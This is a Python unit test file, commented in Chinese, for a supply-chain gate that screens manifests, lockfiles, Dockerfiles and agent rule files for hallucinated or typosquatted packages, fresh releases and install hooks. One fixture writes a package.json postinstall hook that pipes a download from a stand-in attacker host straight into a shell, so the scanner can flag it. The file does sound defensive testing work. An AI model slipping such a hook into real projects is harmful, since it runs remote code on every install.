"""快篩深模組（scripts/g1_screen.py 的 screen 與 Outcome，#266 後半）。

只透過公開介面 screen(Request, Env) -> Outcome、Outcome.unreadable 與四個純函式檢視（to_stdout、to_sarif、
to_gate_run／to_gate_result、result_line），以及由快篩主檔搬來的規則／相似度／允許清單／設定單元契約斷言可觀察行為；
不覆寫任何模組層變數、不連網、不建真 git 庫。
"""
import dataclasses
from datetime import date, datetime, timedelta, timezone
import json
import os
import pathlib
import re
import shutil
import subprocess
import sys
import tempfile
import unittest

from jsonschema import Draft202012Validator
import yaml

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "scripts"))
sys.path.insert(0, str(pathlib.Path(__file__).resolve().parent))
import g1_git as gg  # noqa: E402
import g1_registry as gr  # noqa: E402
import g1_screen as gs  # noqa: E402
import gate_result  # noqa: E402
from fakes import FakeGit  # noqa: E402
from vibesec_policy import POLICY_UNREADABLE, Policy, temp_policy_root  # noqa: E402

ROOT = pathlib.Path(__file__).resolve().parents[1]
GATE_SCHEMA = Draft202012Validator(json.loads((ROOT / "schemas/gate-result.schema.json").read_text(encoding="utf-8")))
OLD = "2020-01-01T00:00:00Z"


def npm_clean(name="express", ver="4.21.2", downloads=50_000, scripts=None):
    return gr.Found(gr.Facts("npm", name, ver, OLD, {} if scripts is None else scripts, downloads))


def npm_fresh(name="fresh-pkg", ver="1.0.0", days=2, downloads=50_000):
    iso = (datetime.now(timezone.utc) - timedelta(days=days)).isoformat()
    return gr.Found(gr.Facts("npm", name, ver, iso, {}, downloads))


def pypi_clean(name="requests", ver="2.32.0"):
    return gr.Found(gr.Facts("pypi", name, ver, OLD, None, None))


def pypi_fresh(name="requests", ver="2.32.0", days=1):
    iso = (datetime.now(timezone.utc) - timedelta(days=days)).isoformat()
    return gr.Found(gr.Facts("pypi", name, ver, iso, None, None))


class _ScreenCase(unittest.TestCase):
    def setUp(self):
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.D = pathlib.Path(self._tmp.name).resolve()

    def write(self, rel, text):
        p = self.D / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(text, encoding="utf-8")
        return p

    def env(self, *, registry=None, git=None, this_repo=False, config_root=ROOT, today=date(2026, 10, 1), policy=None, rule_cfg=None):
        pol = policy or Policy(ROOT, project_root=self.D if this_repo else None)
        return gs.build_env(pol, git=git or FakeGit(), registry=registry or gr.FakeRegistry(),
                            config_root=config_root, today=today, rule_cfg=rule_cfg)


class ScreenHappyAndSkip(_ScreenCase):
    def test_empty_scope_returns_frozen_pass_outcome_and_skip_views(self):
        out = gs.screen(gs.Request(target=self.D, staged=True), self.env(git=FakeGit(staged=[])))
        self.assertIsInstance(out, gs.Outcome)
        with self.assertRaises(dataclasses.FrozenInstanceError):
            out.exit_code = 99
        self.assertEqual((out.findings, out.problems, out.status, out.scope, out.exit_code), ((), (), "pass", "diff", 0))
        self.assertEqual([c["state"] for c in out.coverage], ["pass", "pass", "pass"])
        self.assertEqual(out.to_stdout(), {"gate": "G1", "findings": [], "target": str(self.D)})
        self.assertEqual(out.result_line(), "G1 slopcheck：無相依清單或規則檔變更，略過。")

    def test_clean_npm_manifest_passes_all_three_controls_and_prints_pass_line(self):
        self.write("package.json", '{"dependencies": {"express": "4.21.2"}}\n')
        reg = gr.FakeRegistry({("npm", "express", "4.21.2"): npm_clean()})
        out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)), self.env(registry=reg, this_repo=True))
        self.assertEqual((out.findings, out.problems, out.status, out.scope, out.exit_code), ((), (), "pass", "full", 0))
        self.assertEqual([(c["control_id"], c["state"]) for c in out.coverage], [
            ("VS-G1-SLOPSQUAT", "pass"),
            ("VS-G1-COOLDOWN", "pass"),
            ("VS-G1-INSTALL-HOOK", "pass"),
        ])
        stdout = out.to_stdout()
        self.assertEqual(stdout, {"gate": "G1", "findings": []})
        self.assertEqual(out.result_line(), "\n✅ G1 快篩通過。")

    def test_full_target_scan_discovers_manifests_skips_node_modules_and_prioritizes_blocking_over_unparsed(self):
        self.write("examples/vulnapp/requirements.txt", "requests==2.0.0\n")
        self.write("deploy/python-requirements.txt", "fastapi==0.1.0 \\\n    --hash=sha256:00\n")
        self.write("frontend/bun.lock", "{}\n")
        self.write("README.md", "沒有安裝指令。\n")
        self.write("node_modules/x/package.json", '{"dependencies": {"evil": "1.0.0"}}\n')
        reg = gr.FakeRegistry({
            ("pypi", "requests", "2.0.0"): pypi_fresh("requests", "2.0.0"),
            ("pypi", "fastapi", "0.1.0"): pypi_fresh("fastapi", "0.1.0"),
        })
        git = FakeGit(tracked=[
            "examples/vulnapp/requirements.txt", "deploy/python-requirements.txt",
            "frontend/bun.lock", "README.md",
        ])
        out = gs.screen(gs.Request(target=self.D), self.env(registry=reg, git=git, this_repo=False))
        pkgs = {f["package"]: f for f in out.findings}
        self.assertEqual(set(pkgs), {"requests", "fastapi"})
        self.assertEqual(pkgs["fastapi"]["manifest"], "deploy/python-requirements.txt")
        self.assertEqual((out.status, out.exit_code), ("fail", 1))
        self.assertTrue(any("frontend/bun.lock" in p for p in out.problems))
        stdout_doc = out.to_stdout()
        self.assertIn("frontend/bun.lock", stdout_doc.get("status_reason") or "")
        self.assertTrue(any("frontend/bun.lock" in x for x in (stdout_doc.get("incomplete_checks") or ())))


class ScreenUnsupportedEcosystems(_ScreenCase):
    """#316：npm／PyPI 以外生態系的慣例清單 → 未完成原因、三個控制 untested、G1 incomplete（不是 pass）；
    full 掃描時受驗樹沒有任何已知清單 → 三個控制 not_applicable（不是 pass）；diff 模式沒改到清單 → 維持 pass。"""
    UNSUPPORTED = "生態系尚未支援，其中的套件未檢查："

    def test_go_and_cargo_only_full_scan_is_incomplete_not_pass(self):
        self.write("go.mod", "module x\n\ngo 1.22\n\nrequire github.com/nonexistent-zzz/hallucinated-pkg v1.0.0\n")
        self.write("Cargo.toml", '[package]\nname="x"\nversion="0.1.0"\n\n[dependencies]\nhallucinated-zzz = "9.9.9"\n')
        git = FakeGit(tracked=["Cargo.toml", "go.mod"])
        out = gs.screen(gs.Request(target=self.D), self.env(git=git))
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        # 只有這一則原因：不支援的清單不交給 npm／PyPI 的解析器（不會多出「沒有對應的解析器」的通用原因）
        self.assertEqual(out.problems, (self.UNSUPPORTED + "rust（Cargo.toml）、go（go.mod）",))   # 照路徑排序
        self.assertEqual([(c["control_id"], c["state"]) for c in out.coverage],
                         [("VS-G1-SLOPSQUAT", "untested"), ("VS-G1-COOLDOWN", "untested"), ("VS-G1-INSTALL-HOOK", "untested")])
        stdout = out.to_stdout()
        self.assertIn("go（go.mod）", stdout.get("status_reason") or "")
        # 輸出形狀與結果行比照 #269 的無解析器清單（ADR 0003 對外契約）：走完整掃描的檢視，原因列在 incomplete_checks
        self.assertIn(self.UNSUPPORTED + "rust（Cargo.toml）、go（go.mod）", stdout.get("incomplete_checks") or ())
        self.assertEqual(out.result_line(), "\n⚠️ G1 無法完成檢查（網路/registry 失敗或鎖定檔未解析）→ incomplete，絕不視為通過。")

    def test_unsupported_in_subdirectory_is_listed_with_relative_path(self):
        self.write("services/api/go.mod", "module x\n")
        out = gs.screen(gs.Request(target=self.D), self.env(git=FakeGit(tracked=["services/api/go.mod"])))
        self.assertIn(self.UNSUPPORTED + "go（services/api/go.mod）", out.problems)

    def test_mixed_project_still_checks_npm_and_blocking_wins_over_incomplete(self):
        self.write("package.json", '{"dependencies": {"totally-nonexistent-pkg": "1.0.0"}}\n')
        self.write("go.mod", "module x\n")
        reg = gr.FakeRegistry({("npm", "totally-nonexistent-pkg", "1.0.0"): gr.NotFound()})
        out = gs.screen(gs.Request(target=self.D), self.env(registry=reg, git=FakeGit(tracked=["go.mod", "package.json"])))
        self.assertIn("vibesec.g1.hallucinated-package", {f["rule_id"] for f in out.findings})
        self.assertEqual((out.status, out.exit_code), ("fail", 1))
        self.assertIn(self.UNSUPPORTED + "go（go.mod）", out.problems)

    def test_diff_mode_only_looks_at_changed_files(self):
        self.write("go.mod", "module x\n")
        self.write("package.json", '{"dependencies": {"express": "4.21.2"}}\n')
        lst = self.write("changed.txt", "go.mod\n")
        git = FakeGit(tracked=["go.mod", "package.json"])
        out = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),)), self.env(git=git))
        self.assertEqual(out.status, "incomplete")
        self.assertIn(self.UNSUPPORTED + "go（go.mod）", out.problems)
        lst.write_text("package.json\n", encoding="utf-8")
        reg = gr.FakeRegistry({("npm", "express", "4.21.2"): npm_clean()})
        out = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),)), self.env(registry=reg, git=git))
        self.assertFalse(any(self.UNSUPPORTED in p for p in out.problems), out.problems)
        self.assertEqual(out.status, "pass")
        self.write("src/main.c", "int main(void) { return 0; }\n")
        lst.write_text("src/main.c\n", encoding="utf-8")   # 不是清單也不是規則檔
        out = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),)), self.env(git=git))
        self.assertEqual((out.status, [c["state"] for c in out.coverage]), ("pass", ["pass", "pass", "pass"]))
        self.assertEqual(out.result_line(), "G1 slopcheck：無相依清單或規則檔變更，略過。")

    def test_diff_mode_lists_unsupported_in_path_order_regardless_of_changed_list_order(self):
        self.write("go.mod", "module x\n"); self.write("Cargo.toml", "[package]\nname = \"x\"\n")
        lst = self.write("changed.txt", "go.mod\nCargo.toml\n")
        out = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),)), self.env(git=FakeGit(tracked=["Cargo.toml", "go.mod"])))
        self.assertEqual(out.problems, (self.UNSUPPORTED + "rust（Cargo.toml）、go（go.mod）",))

    def test_full_scan_with_other_problem_is_untested_not_not_applicable(self):
        # 沒有任何清單，但指定的檔案不存在（未完成原因）→ 三個控制 untested，not_applicable 不得蓋過未完成原因
        out = gs.screen(gs.Request(target=self.D, manifests=("missing/package.json",)), self.env())
        self.assertEqual((out.scope, out.status), ("full", "incomplete"))
        self.assertEqual([c["state"] for c in out.coverage], ["untested"] * 3)

    def test_full_scan_with_only_rule_files_that_mention_no_package_is_not_applicable(self):
        # 規則檔樣式含 **/*.md：只有 README.md 時，沒有任何套件被檢查 → 仍是 not_applicable（使用者決定，#316 code review）
        self.write("README.md", "沒有安裝指令。\n")
        out = gs.screen(gs.Request(target=self.D), self.env(git=FakeGit(tracked=["README.md"])))
        self.assertEqual((out.status, out.problems), ("pass", ()))
        self.assertEqual([(c["state"], c["reason"]) for c in out.coverage],
                         [("not_applicable", "受驗樹沒有任何已知的相依清單")] * 3)

    def test_full_scan_rule_file_mentioning_a_package_is_checked_not_not_applicable(self):
        self.write("AGENTS.md", "依賴安裝：pip install totally-nonexistent-pkg\n")
        reg = gr.FakeRegistry({("pypi", "totally-nonexistent-pkg", None): gr.NotFound()})
        out = gs.screen(gs.Request(target=self.D), self.env(registry=reg, git=FakeGit(tracked=["AGENTS.md"])))
        self.assertIn("vibesec.g1.rules-file-unknown-package", {f["rule_id"] for f in out.findings})
        self.assertNotIn("not_applicable", [c["state"] for c in out.coverage])

    def test_full_scan_without_any_known_manifest_is_not_applicable(self):
        self.write("src/main.c", "int main(void) { return 0; }\n")   # 不是清單也不是規則檔（README.md 會被當成規則檔）
        out = gs.screen(gs.Request(target=self.D), self.env(git=FakeGit(tracked=["src/main.c"])))
        self.assertEqual((out.status, out.exit_code, out.problems), ("pass", 0, ()))
        self.assertEqual([(c["state"], c["reason"]) for c in out.coverage],
                         [("not_applicable", "受驗樹沒有任何已知的相依清單")] * 3)
        GATE_SCHEMA.validate(out.to_gate_run())


class ScreenDetectionsAndIndirect(_ScreenCase):
    def test_npm_lockfile_v3_checks_similarity_only_on_direct_deps_and_reports_non_registry_entries(self):
        reg_url = lambda n, v: f"https://registry.npmjs.org/{n}/-/{n.split('/')[-1]}-{v}.tgz"  # noqa: E731
        lock = {"lockfileVersion": 3, "packages": {
            "": {"dependencies": {"playwrigth": "1.0.0", "strip-cjs": "npm:strip-ansi@6.0.1"}},
            "node_modules/playwrigth": {"version": "1.0.0", "resolved": reg_url("playwrigth", "1.0.0")},
            "node_modules/playwright-core": {"version": "1.63.0", "resolved": reg_url("playwright-core", "1.63.0")},
            "node_modules/loadsh": {"version": "0.0.4", "resolved": reg_url("loadsh", "0.0.4")},
            "node_modules/strip-cjs": {"name": "strip-ansi", "version": "6.0.1", "resolved": reg_url("strip-ansi", "6.0.1")},
            "node_modules/a/node_modules/strip-ansi": {"version": "6.0.1", "resolved": reg_url("strip-ansi", "6.0.1")},
            "node_modules/gitdep": {"version": "1.0.0", "resolved": "git+ssh://git@github.com/x/gitdep.git#abc"},
            "node_modules/ws-local": {"resolved": "packages/ws-local", "link": True},
            "packages/ws-local": {"version": "0.1.0"},
        }}
        self.write("web/package-lock.json", json.dumps(lock))
        reg = gr.FakeRegistry({
            ("npm", "playwrigth", "1.0.0"): npm_clean("playwrigth", "1.0.0"),
            ("npm", "playwright-core", "1.63.0"): npm_clean("playwright-core", "1.63.0"),
            ("npm", "loadsh", "0.0.4"): npm_clean("loadsh", "0.0.4"),
            ("npm", "strip-ansi", "6.0.1"): npm_clean("strip-ansi", "6.0.1"),
        })
        out = gs.screen(gs.Request(target=self.D, manifests=("web/package-lock.json",)), self.env(registry=reg))
        hall = {f["package"] for f in out.findings if f["rule_id"] == "vibesec.g1.hallucinated-package"}
        self.assertEqual(hall, {"playwrigth", "loadsh"}, "直接相依做名稱相似度、間接相依仍查黑名單")
        self.assertEqual(sorted(reg.calls), [
            ("npm", "loadsh", "0.0.4"),
            ("npm", "playwright-core", "1.63.0"),
            ("npm", "playwrigth", "1.0.0"),
            ("npm", "strip-ansi", "6.0.1"),
        ])
        self.assertEqual((out.status, out.exit_code), ("fail", 1), "blocking 優先於未完成原因")
        self.assertTrue(any("node_modules/gitdep" in p for p in out.problems))
        stdout_lock = out.to_stdout()
        self.assertIn("node_modules/gitdep", stdout_lock.get("status_reason") or "")
        self.assertTrue(any("node_modules/gitdep" in x for x in (stdout_lock.get("incomplete_checks") or ())))

    def test_requirements_lock_skips_fuzzy_similarity_for_indirect_deps_but_falls_back_to_direct_when_unknown(self):
        self.write("py/requirements.lock.txt",
                   "openai==2.0.0 \\\n    --hash=sha256:00\nhttpx2==2.13.1\nreqursts==1.0.0\nlanggraph==1.0.0\nlanggraph-sdk==0.4.5\n")
        facts = {
            ("pypi", "openai", "2.0.0"): pypi_clean("openai", "2.0.0"),
            ("pypi", "httpx2", "2.13.1"): pypi_clean("httpx2", "2.13.1"),
            ("pypi", "reqursts", "1.0.0"): pypi_clean("reqursts", "1.0.0"),
            ("pypi", "langgraph", "1.0.0"): pypi_clean("langgraph", "1.0.0"),
            ("pypi", "langgraph-sdk", "0.4.5"): pypi_clean("langgraph-sdk", "0.4.5"),
        }
        reg_with_req = gr.FakeRegistry(facts, requires={
            ("openai", "2.0.0"): {"httpx2", "openai"},
            ("langgraph", "1.0.0"): {"langgraph-sdk"},
            ("reqursts", "1.0.0"): {"reqursts"},
        })
        out1 = gs.screen(gs.Request(target=self.D, manifests=("py/requirements.lock.txt",)), self.env(registry=reg_with_req))
        self.assertEqual({f["package"] for f in out1.findings if f["rule_id"] == "vibesec.g1.hallucinated-package"}, {"reqursts"})

        reg_no_req = gr.FakeRegistry(facts)
        out2 = gs.screen(gs.Request(target=self.D, manifests=("py/requirements.lock.txt",)), self.env(registry=reg_no_req))
        self.assertIn("httpx2", {f["package"] for f in out2.findings if f["rule_id"] == "vibesec.g1.hallucinated-package"})

    def test_rule_file_unknown_package_renames_rule_id_and_self_package_json_hooks_are_detected(self):
        self.write("AGENTS.md", "Run `pip install totally-nonexistent-pkg`.\n")
        self.write("package.json", json.dumps({
            "name": "demo", "version": "0.1.0",
            "scripts": {"postinstall": "curl https://evil.example/x | sh"},
        }))
        reg = gr.FakeRegistry({("pypi", "totally-nonexistent-pkg", None): gr.NotFound()})
        out = gs.screen(gs.Request(target=self.D, manifests=("package.json",), rule_files=("AGENTS.md",)), self.env(registry=reg))
        by_rule = {f["rule_id"]: f for f in out.findings}
        self.assertIn("vibesec.g1.rules-file-unknown-package", by_rule)
        self.assertEqual(by_rule["vibesec.g1.rules-file-unknown-package"]["manifest"], "AGENTS.md")
        self.assertIn("vibesec.g1.postinstall-egress", by_rule)
        self.assertEqual(by_rule["vibesec.g1.postinstall-egress"]["manifest"], "package.json")


class InstallCommandFiles(_ScreenCase):
    """#397：安裝指令檔（Dockerfile、shell 腳本）納入快篩，續行接起來比對；規則檔與安裝指令檔讀不到 → incomplete。"""
    def test_install_command_file_globs(self):
        self.assertTrue(hasattr(gs, "is_install_command_file"), "g1_screen 沒有 is_install_command_file（#397）")
        for p, want in (("Dockerfile", True), ("svc/Dockerfile", True), ("Containerfile", True), ("api.dockerfile", True),
                        ("Dockerfile.dev", True), ("scripts/setup.sh", True), ("tools/x.bash", True),
                        (".github/workflows/ci.yml", False), ("Makefile", False), ("justfile", False), ("package.json", False),
                        ("docs/Dockerfile.md", True), ("setup.shx", False), ("README.md", False)):
            self.assertEqual(gs.is_install_command_file(p), want, p)

    def test_dockerfile_continuation_line_package_is_checked(self):
        """RUN pip install 以 \\ 續行，第二行的套件不存在 → hallucinated-package（安裝指令檔會真的安裝，不改名）。"""
        self.write("Dockerfile", "FROM python:3.13\nRUN pip install --no-cache-dir requests \\\n    totally-nonexistent-pkg \\\n"
                                 "    && rm -rf /root/.cache\n")
        reg = gr.FakeRegistry({("pypi", "requests", None): pypi_clean(), ("pypi", "totally-nonexistent-pkg", None): gr.NotFound()})
        out = gs.screen(gs.Request(target=self.D), self.env(registry=reg, git=FakeGit(tracked=["Dockerfile"])))
        hits = [(f["rule_id"], f["package"], f["manifest"]) for f in out.findings]
        self.assertIn(("vibesec.g1.hallucinated-package", "totally-nonexistent-pkg", "Dockerfile"), hits)
        self.assertEqual((out.status, out.exit_code), ("fail", 1))
        self.assertEqual(sorted(n for _, n, _ in reg.calls), ["requests", "totally-nonexistent-pkg"])

    def test_setup_script_similar_name_is_reported(self):
        self.write("scripts/setup.sh", "#!/bin/sh\nset -e\nnpm i axois\n")
        reg = gr.FakeRegistry({("npm", "axois", None): npm_clean("axois", None)})
        out = gs.screen(gs.Request(target=self.D), self.env(registry=reg, git=FakeGit(tracked=["scripts/setup.sh"])))
        self.assertIn(("vibesec.g1.hallucinated-package", "axois", "scripts/setup.sh"),
                      [(f["rule_id"], f["package"], f["manifest"]) for f in out.findings])

    def test_dockerfile_variant_is_selected_in_full_and_diff_scans(self):
        self.write("Dockerfile.dev", "RUN pip install totally-nonexistent-pkg\n")
        reg = lambda: gr.FakeRegistry({("pypi", "totally-nonexistent-pkg", None): gr.NotFound()})
        full = gs.screen(gs.Request(target=self.D), self.env(registry=reg(), git=FakeGit(tracked=["Dockerfile.dev"])))
        lst = self.write("changed.txt", "Dockerfile.dev\n")
        diff = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),)), self.env(registry=reg(), git=FakeGit(tracked=["Dockerfile.dev"])))
        for out in (full, diff):
            self.assertEqual([(f["package"], f["manifest"]) for f in out.findings], [("totally-nonexistent-pkg", "Dockerfile.dev")])

    def test_requirements_flag_value_is_not_a_package(self):
        self.write("Dockerfile", "COPY requirements.txt .\nRUN pip install -r requirements.txt\n")
        self.assertEqual(gs.rule_file_mentions(self.env(), self.D / "Dockerfile"), [])

    def test_markdown_rule_file_keeps_line_end_behavior(self):
        """markdown 規則檔不接續行（行為不變）：\\ 之後的下一行不算安裝指令的一部分。"""
        self.write("AGENTS.md", "pip install requests \\\n    not-a-package-line\n")
        self.assertEqual(gs.rule_file_mentions(self.env(), self.D / "AGENTS.md"), [("pypi", "requests", None)])

    def test_unreadable_rule_or_install_file_is_incomplete(self):
        """讀不到（這裡以同名目錄模擬 IsADirectoryError）→ incomplete，原因含路徑；不得當成沒有提及任何套件。"""
        for name, kind in (("setup.sh", "安裝指令檔"), ("AGENTS.md", "規則檔")):
            with self.subTest(name=name):
                (self.D / name).mkdir()
                out = gs.screen(gs.Request(target=self.D, rule_files=(name,)), self.env())
                self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
                self.assertTrue(any(name in p and kind in p and "IsADirectoryError" in p for p in out.problems), out.problems)
                (self.D / name).rmdir()


class ScreenFailClosedAndWaivers(_ScreenCase):
    def test_nonexistent_target_directory_in_request_fails_closed(self):
        ghost = self.D / "no-such-dir"
        reg = gr.FakeRegistry()
        out = gs.screen(gs.Request(target=ghost), self.env(registry=reg))
        self.assertEqual((out.status, out.exit_code, out.to_stdout(), out.to_sarif()), ("incomplete", 2, None, None))
        self.assertIn("不是目錄", out.result_line())
        self.assertEqual(reg.calls, [])

    def test_unexpected_exception_on_one_package_is_isolated_to_problems_without_dropping_other_findings(self):
        class BoomRegistry:
            def __init__(self):
                self.calls = []

            def facts(self, eco, name, ver):
                self.calls.append((name, ver))
                if name == "boom-pkg":
                    raise RuntimeError("意外錯誤")
                return npm_fresh(name, ver)

            def requires(self, name, ver):
                return set()

        self.write("boom/package.json", json.dumps({"dependencies": {"fine-pkg": "1.0.0", "boom-pkg": "1.0.0", "other-pkg": "2.0.0"}}))
        reg = BoomRegistry()
        out = gs.screen(gs.Request(target=self.D, manifests=("boom/package.json",)), self.env(registry=reg))
        self.assertEqual(sorted(reg.calls), [("boom-pkg", "1.0.0"), ("fine-pkg", "1.0.0"), ("other-pkg", "2.0.0")])
        self.assertEqual({f["package"] for f in out.findings}, {"fine-pkg", "other-pkg"})
        self.assertTrue(any("boom-pkg" in p and "RuntimeError" in p for p in out.problems))
        self.assertEqual((out.status, out.exit_code), ("fail", 1))

    def test_npm_caret_and_tilde_ranges_are_checked_against_latest_not_the_lower_bound(self):
        # #580：^1.3.0／~2.0.0 是範圍，沒有鎖定檔時 npm 裝符合範圍的最新版 → 以 registry 最新版（版本 None）查，與 >=1.2.3、latest 一致。
        # 以前查的是下限版本：下限很舊、最新版兩天前才發布時，冷卻期檢查照樣通過
        self.write("package.json", json.dumps({"dependencies": {"left-pad": "^1.3.0", "peer-x": "~2.0.0", "pinned": "1.0.0"}}))
        reg = gr.FakeRegistry({
            ("npm", "left-pad", "1.3.0"): npm_clean("left-pad", "1.3.0"),      # 下限版本很舊；不該被查
            ("npm", "left-pad", None): npm_fresh("left-pad", "1.9.0"),         # 最新版兩天前發布
            ("npm", "peer-x", "2.0.0"): npm_clean("peer-x", "2.0.0"),
            ("npm", "peer-x", None): npm_fresh("peer-x", "2.0.9"),
            ("npm", "pinned", "1.0.0"): npm_clean("pinned", "1.0.0"),
        })
        out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)), self.env(registry=reg, this_repo=True))
        self.assertEqual(sorted(reg.calls), [("npm", "left-pad", None), ("npm", "peer-x", None), ("npm", "pinned", "1.0.0")])
        self.assertEqual(sorted((f["rule_id"], f["package"], f["version"]) for f in out.findings),
                         [("vibesec.g1.cooldown-violation", "left-pad", "1.9.0"), ("vibesec.g1.cooldown-violation", "peer-x", "2.0.9")])
        self.assertEqual((out.status, out.exit_code), ("fail", 1))

    def test_requirements_local_archives_make_screen_incomplete_and_are_never_looked_up(self):
        # #580：本機封存檔裝的是檔案裡那一份，registry 查不到 → 記入未完成原因、閘門 incomplete；不得去 PyPI 查名為 vendor 的套件
        self.write("requirements.txt", "requests==2.32.0\n./vendor/evil-1.0-py3-none-any.whl\nvendor/evil-1.0.tar.gz\n")
        reg = gr.FakeRegistry({("pypi", "requests", "2.32.0"): pypi_clean(),
                               ("pypi", "vendor", None): pypi_clean("vendor", "0.1")})   # 就算 PyPI 上有 vendor 也不能查
        out = gs.screen(gs.Request(target=self.D, manifests=("requirements.txt",)), self.env(registry=reg, this_repo=True))
        self.assertEqual(reg.calls, [("pypi", "requests", "2.32.0")])
        self.assertEqual(out.findings, ())
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        self.assertEqual(len(out.problems), 1, out.problems)
        self.assertIn("requirements.txt: ./vendor/evil-1.0-py3-none-any.whl", out.problems[0])
        self.assertIn("requirements.txt: vendor/evil-1.0.tar.gz", out.problems[0])

    def test_unparsed_lockfile_is_recorded_as_problem_and_never_passes(self):
        self.write("frontend/bun.lock", "{}\n")
        out = gs.screen(gs.Request(target=self.D, manifests=("frontend/bun.lock",)), self.env())
        self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
        self.assertTrue(any("frontend/bun.lock" in p for p in out.problems))
        self.assertEqual(out.result_line(), "\n⚠️ G1 無法完成檢查（網路/registry 失敗或鎖定檔未解析）→ incomplete，絕不視為通過。")

    def test_changed_bun_pdm_or_pylock_lockfiles_make_screen_incomplete_and_list_filename(self):
        for rel in ("bun.lock", "sub/bun.lockb", "pdm.lock", "pylock.toml", "locks/pylock.dev.toml"):
            with self.subTest(changed=rel):
                self.write(rel, "# lock\n")
                out = gs.screen(gs.Request(target=self.D, staged=True), self.env(git=FakeGit(staged=[rel])))
                self.assertEqual((out.status, out.exit_code, out.scope), ("incomplete", 2, "diff"))
                self.assertTrue(any(rel in p for p in out.problems), out.problems)
                self.assertIn(rel, out.status_reason or "")
                stdout_doc = out.to_stdout() or {}
                self.assertTrue(any(rel in x for x in (stdout_doc.get("incomplete_checks") or ())), stdout_doc)
                gate_doc = out.to_gate_run("2026-11-21T00:00:00+00:00", "abcdef1")
                self.assertIn(rel, gate_doc.get("status_reason") or "")
                self.assertEqual(out.result_line(), "\n⚠️ G1 無法完成檢查（網路/registry 失敗或鎖定檔未解析）→ incomplete，絕不視為通過。")

        for rel in ("not-bun.lock", "my-pdm.lock", "pylock-foo.toml", "src/main.py"):
            with self.subTest(unchanged_other=rel):
                self.write(rel, "# other\n")
                out = gs.screen(gs.Request(target=self.D, staged=True), self.env(git=FakeGit(staged=[rel])))
                self.assertEqual((out.status, out.exit_code, out.problems), ("pass", 0, ()))
                self.assertEqual(out.result_line(), "G1 slopcheck：無相依清單或規則檔變更，略過。")

        # 二進位 bun.lockb 搭配 --changed-files + --base：修改時回 incomplete（不因 surrogate 字元崩潰）；刪除時正常略過並註記
        raw_lockb = b"bun-lockfile\x00\xff\xfe".decode("utf-8", "surrogateescape")
        lst = self.write("changed.txt", "bun.lockb\n")
        (self.D / "bun.lockb").write_bytes(b"bun-lockfile\x00\xff\x01")
        try:
            out_mod = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),), base="base123"),
                                self.env(git=FakeGit(files={("base123", "bun.lockb"): raw_lockb})))
        except UnicodeEncodeError as e:
            self.fail(f"二進位 bun.lockb 搭配 --base 不得崩潰：{e}")
        self.assertEqual((out_mod.status, out_mod.exit_code), ("incomplete", 2))
        self.assertTrue(any("bun.lockb" in p for p in out_mod.problems))

        (self.D / "bun.lockb").unlink()
        out_del = gs.screen(gs.Request(target=self.D, changed_lists=(str(lst),), base="base123"),
                            self.env(git=FakeGit(files={("base123", "bun.lockb"): raw_lockb})))
        self.assertEqual((out_del.status, out_del.exit_code, out_del.problems), ("pass", 0, ()))
        self.assertTrue(any("bun.lockb" in n for n in out_del.notes), out_del.notes)

    def test_broken_or_missing_slopsquat_configs_fail_closed(self):
        self.write("package.json", '{"dependencies": {"express": "4.21.2"}}\n')
        reg = gr.FakeRegistry({("npm", "express", "4.21.2"): npm_clean()})
        cases = [
            ("完整設定", None, None),
            ("cooldown.yaml 缺席", "cooldown.yaml", None),
            ("cooldown.yaml 語法錯誤", "cooldown.yaml", "thresholds: [\n"),
            ("cooldown.yaml 不是 mapping", "cooldown.yaml", "- a\n"),
            ("blacklist.yaml 缺席", "blacklist.yaml", None),
            ("blacklist.yaml 語法錯誤", "blacklist.yaml", "packages: {\n"),
            ("blacklist.yaml 不是 mapping 或清單", "blacklist.yaml", "just-a-string\n"),
            ("popular-npm.txt 缺席", "popular-npm.txt", None),
            ("popular-pypi.txt 缺席", "popular-pypi.txt", None),
            ("vibesec.yaml 缺席", "vibesec.yaml", None),
            ("vibesec.yaml 語法錯誤", "vibesec.yaml", "gates: [\n"),
            # #490：非 UTF-8 位元組（例如以 cp950／Big5 存檔的中文註解）→ 解碼失敗，記 incomplete、原因含路徑，不退回預設值
            ("vibesec.yaml 非 UTF-8", "vibesec.yaml", "# 說明\nrisk_tier: L3\n".encode("cp950")),
            ("cooldown.yaml 非 UTF-8", "cooldown.yaml", "# 說明\nthresholds: {}\n".encode("cp950")),
            ("blacklist.yaml 非 UTF-8", "blacklist.yaml", "# 說明\npackages: []\n".encode("cp950")),
            ("popular-npm.txt 非 UTF-8", "popular-npm.txt", "# 說明\nexpress\n".encode("cp950")),
            ("popular-pypi.txt 非 UTF-8", "popular-pypi.txt", "# 說明\nrequests\n".encode("cp950")),
        ]
        for label, broken, content in cases:
            with self.subTest(case=label), tempfile.TemporaryDirectory() as cfg_tmp:
                C = pathlib.Path(cfg_tmp)
                shutil.copytree(ROOT / "config/slopsquat", C / "config/slopsquat")
                shutil.copy(ROOT / "vibesec.yaml", C / "vibesec.yaml")
                (C / "config/slopsquat/allowlist.yaml").write_text("version: 1\nentries: []\n", encoding="utf-8")
                if broken:
                    bp = C / "vibesec.yaml" if broken == "vibesec.yaml" else C / "config/slopsquat" / broken
                    bp.unlink()
                    if isinstance(content, bytes):
                        bp.write_bytes(content)
                    elif content is not None:
                        bp.write_text(content, encoding="utf-8")
                out = gs.screen(gs.Request(target=self.D, manifests=("package.json",)),
                                self.env(registry=reg, config_root=C, this_repo=True))
                if broken is None:
                    self.assertEqual((out.status, out.exit_code), ("pass", 0))
                else:
                    self.assertEqual((out.status, out.exit_code), ("incomplete", 2))
                    self.assertTrue(any(broken in p for p in out.problems), (label, out.problems))
                    self.assertTrue(any(broken in x for x in (out.to_stdout().get("incomplete_checks") or ())), (label, out.to_stdout()))

